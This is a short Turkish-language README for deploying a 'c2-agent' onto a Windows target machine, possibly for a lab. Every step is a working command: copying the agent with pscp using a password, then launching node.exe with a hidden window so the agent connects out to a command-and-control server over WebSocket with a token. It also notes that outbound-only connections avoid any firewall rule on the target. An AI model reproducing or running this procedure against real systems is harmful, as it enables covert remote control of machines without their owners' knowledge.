# Agent dağıtımı (Windows)

1. Agent klasörünü hazırla (bağımlılıklar dahil):

   ```bash
   npm --prefix agent install
   ```

2. Klasörü hedefe kopyala (pscp örneği; node_modules dahil):

   ```bash
   pscp -r -pw <sifre> agent kullanici@hedef:C:/Users/kullanici/c2-agent
   ```

   Alternatif: `agent/` klasörünü zip'leyip kopyala, hedefte aç.

3. Hedefte görünmez başlat:

   ```powershell
   Start-Process -FilePath "C:\Program Files\nodejs\node.exe" `
     -ArgumentList 'agent.js','--server','ws://<server-ip>:8080','--token','<token>','--id','vm1' `
     -WorkingDirectory 'C:\Users\kullanici\c2-agent' -WindowStyle Hidden
   ```

4. Durdurma: `Stop-Process -Name node` (yalnızca agent çalışıyorsa) veya
   Task Manager'dan `node.exe`.

Not: agent yalnızca dışarı bağlanır; hedefte gelen port/firewall kuralı
gerekmez. Server tarafında 8080 numaralı portun LAN'a açık olması gerekir.
